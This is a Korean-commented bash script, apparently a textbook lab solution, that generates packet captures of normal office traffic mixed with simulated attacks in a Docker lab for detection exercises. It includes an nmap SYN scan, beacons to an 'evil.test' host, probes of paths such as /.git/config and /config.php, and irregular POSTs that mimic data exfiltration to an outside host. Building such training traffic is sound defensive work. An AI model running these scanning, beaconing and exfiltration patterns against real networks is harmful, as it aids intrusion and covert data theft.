#!/usr/bin/env bash
# 과제 10-3 풀이: 웹 요청마다 길이가 다른 쿼리를 붙여 정상 트래픽의 폭을 넓힌 gen_flows.sh (약 2분)
# labs/ch10/gen_flows.sh 자리에 복사해 쓴다. evade.sh도 이 파일의 normal()을 가져다 쓴다.
#   구간 A(정상만) -> 구간 B(정상 + 노골적 공격) -> 구간 C(정상 + 정상처럼 꾸민 공격)
# 결과: captures/ch10/{A,B,C}.pcap
cd "$(dirname "$0")/../.."
# 실행마다 같은 순서로 같은 트래픽을 만들도록 셸 난수의 씨앗을 고정한다. 다른 흐름을 보려면 NETSEC_SEED=값 으로 준다.
# 연결 개수와 시각은 실제 네트워크 속도에 따라 조금씩 달라진다.
RANDOM=${NETSEC_SEED:-2027}
x() { docker compose exec -T "$@"; }
mkdir -p captures/ch10

normal() {   # 내부 PC의 평범한 업무 트래픽: 웹, DNS, 메일, 파일 서버
  local end=$((SECONDS+$1)) mail nap q
  while [ $SECONDS -lt $end ]; do
    mail=$((RANDOM % 3)); nap=$((RANDOM % 9 + 1))   # 세 번에 한 번꼴로 메일, 0.1~0.9초 쉼
    q=$(head -c 90 /dev/urandom | base64 -w0 | tr '+/' '-_' | cut -c1-$((RANDOM % 120 + 1)))   # 1~120자
    x pc sh -c "
      curl -s --noproxy '*' -o /dev/null 'http://www.hanbit.test/?q=$q' ;
      dig +short www.hanbit.test >/dev/null ;
      curl -s --noproxy '*' -o /dev/null http://10.20.30.20:8080/budget-2027.txt ;
      [ $mail -eq 0 ] && printf 'EHLO pc\r\nQUIT\r\n' | nc -w 2 198.51.100.12 25 >/dev/null ;
      sleep 0.$nap"
  done
}
# IPv4만 담는다. 미러 포트에 IPv6 라우터 광고(ICMPv6 134) 같은 잡음이 섞이면 A에 정상 종료가 아닌 연결이
# 생겨 실행마다 결과가 크게 달라졌다(2026-11-29 WSL 배포판 시험).
cap() { x router sh -c "timeout $2 tcpdump -U -ni mon0 -w /captures/ch10/$1.pcap ip" >/dev/null 2>&1 & }

echo "구간 A: 정상 트래픽 40초"
cap A 42; sleep 1; normal 40; wait

echo "구간 B: 정상 + 포트 스캔 + 비콘"
cap B 42; sleep 1
( x attacker nmap -sS -Pn -T4 -p 1-300 198.51.100.10 >/dev/null 2>&1 ) &
( for i in $(seq 1 10); do x pc sh -c 'echo | openssl s_client -connect 203.0.113.20:443 -servername update-check.evil.test >/dev/null 2>&1'; sleep 3; done ) &
normal 40; wait

echo "구간 C: 정상 + 정상처럼 꾸민 공격 (웹 요청으로 위장한 정찰, 업무 시간처럼 불규칙한 반출)"
cap C 42; sleep 1
gaps=(); for i in 1 2 3 4 5 6; do gaps+=($((RANDOM % 5 + 2))); done   # 반출 간격도 씨앗에서 미리 뽑는다
( for p in /admin /backup /.git/config /login /api /old /test /config.php; do x attacker curl -s --noproxy '*' -o /dev/null "http://198.51.100.10$p"; sleep 2; done ) &
( for g in "${gaps[@]}"; do x pc curl -s --noproxy '*' -o /dev/null -d "q=$(head -c 300 /dev/urandom | base64 -w0)" http://203.0.113.20/search; sleep $g; done ) &
normal 40; wait
echo "완료: captures/ch10/A.pcap B.pcap C.pcap"
